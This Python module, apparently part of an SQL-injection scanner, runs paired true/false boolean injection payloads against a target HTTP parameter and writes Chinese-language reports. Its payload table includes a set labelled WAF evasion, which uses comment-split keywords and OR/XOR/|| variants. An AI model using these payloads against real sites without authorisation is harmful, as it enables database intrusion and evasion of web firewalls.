from __future__ import annotations

import json
from dataclasses import asdict, dataclass
from datetime import datetime
from pathlib import Path

from .compare import CompareResult, PairComparison, run_comparison
from .engine import ScanOptions
from .model import HttpRequest
from .parameters import ParameterTarget


SQLI_PAIR_SETS: dict[str, tuple[tuple[str, str, str], ...]] = {
    "semantic": (
        ("numeric-equality", "1 AND 1=1", "1 AND 1=2"),
        ("greater-than", "1 AND 2>1", "1 AND 2>2"),
        ("like", "1 AND 1 LIKE 1", "1 AND 1 LIKE 2"),
        (
            "between",
            "1 AND 1 BETWEEN 1 AND 1",
            "1 AND 1 BETWEEN 2 AND 2",
        ),
        ("quoted-equality", "1' AND '1'='1", "1' AND '1'='2"),
    ),
    "waf-evasion": (
        ("comment-or", "1'/**/OR/**/1=1#", "1'/**/OR/**/1=2#"),
        ("keyword-split", "1' O/**/R 1=1#", "1' O/**/R 1=2#"),
        ("or-true-false", "1' OR TRUE#", "1' OR FALSE#"),
        ("pipe-or", "1'||'1'='1", "1'||'1'='2"),
        ("xor", "1' XOR 1=1#", "1' XOR 1=2#"),
        ("like", "1' OR 1 LIKE 1#", "1' OR 1 LIKE 2#"),
        (
            "between",
            "1' OR 1 BETWEEN 1 AND 1#",
            "1' OR 1 BETWEEN 2 AND 2#",
        ),
    ),
}


@dataclass
class MatrixPairRun:
    label: str
    true_payload: str
    false_payload: str
    differential: bool
    confidence: int
    strategy: str | None
    output_dir: str
    comparison_report: str


@dataclass
class MatrixResult:
    pair_set: str
    success: bool
    best: MatrixPairRun | None
    runs: list[MatrixPairRun]
    report_paths: dict[str, str]


def run_semantic_matrix(
    *,
    request: HttpRequest,
    target: ParameterTarget,
    pair_set: str,
    profile: str,
    output_dir: str | Path,
    options: ScanOptions,
) -> MatrixResult:
    pairs = SQLI_PAIR_SETS.get(pair_set)
    if not pairs:
        raise ValueError(f"unknown SQLi pair set: {pair_set}")

    root = Path(output_dir)
    root.mkdir(parents=True, exist_ok=True)
    runs: list[MatrixPairRun] = []
    winner: MatrixPairRun | None = None

    for index, (label, true_payload, false_payload) in enumerate(pairs, start=1):
        pair_dir = root / f"{index:02d}-{label}"
        comparison = run_comparison(
            request=request,
            target=target,
            true_payload=true_payload,
            false_payload=false_payload,
            profile=profile,
            output_dir=pair_dir,
            options=options,
        )
        best = comparison.best
        run = MatrixPairRun(
            label=label,
            true_payload=true_payload,
            false_payload=false_payload,
            differential=best is not None,
            confidence=best.confidence if best else 0,
            strategy=best.strategy_key if best else None,
            output_dir=str(pair_dir),
            comparison_report=str(comparison.report_paths["markdown"]),
        )
        runs.append(run)
        if best is not None:
            winner = run
            break

    json_path = root / "matrix.json"
    markdown_path = root / "matrix.md"
    result = MatrixResult(
        pair_set=pair_set,
        success=winner is not None,
        best=winner,
        runs=runs,
        report_paths={
            "json": str(json_path),
            "markdown": str(markdown_path),
        },
    )
    json_path.write_text(
        json.dumps(asdict(result), ensure_ascii=False, indent=2),
        encoding="utf-8",
    )
    markdown_path.write_text(_markdown(result), encoding="utf-8")
    return result


def _markdown(result: MatrixResult) -> str:
    lines = [
        "# SQLi 多语义差分矩阵",
        "",
        f"- 时间：{datetime.now().astimezone().isoformat(timespec='seconds')}",
        f"- Pair set：`{result.pair_set}`",
        f"- 结果：{'VERIFIED' if result.success else 'NOT VERIFIED'}",
        "",
        "| 标签 | True payload | False payload | 差分 | 置信度 | 策略 |",
        "|---|---|---|---|---:|---|",
    ]
    for run in result.runs:
        lines.append(
            "| {label} | `{true}` | `{false}` | {diff} | {confidence} | `{strategy}` |".format(
                label=run.label,
                true=run.true_payload.replace("|", "\\|"),
                false=run.false_payload.replace("|", "\\|"),
                diff="YES" if run.differential else "no",
                confidence=run.confidence,
                strategy=run.strategy or "-",
            )
        )
    if result.best:
        lines.extend(
            [
                "",
                "## 最佳组合",
                "",
                f"- 标签：`{result.best.label}`",
                f"- 策略：`{result.best.strategy}`",
                f"- 置信度：{result.best.confidence}",
                f"- 报告：`{result.best.comparison_report}`",
                "",
            ]
        )
    lines.extend(
        [
            "",
            "> 多语义矩阵在第一组稳定真/假差分出现后停止。",
            "",
        ]
    )
    return "\n".join(lines)
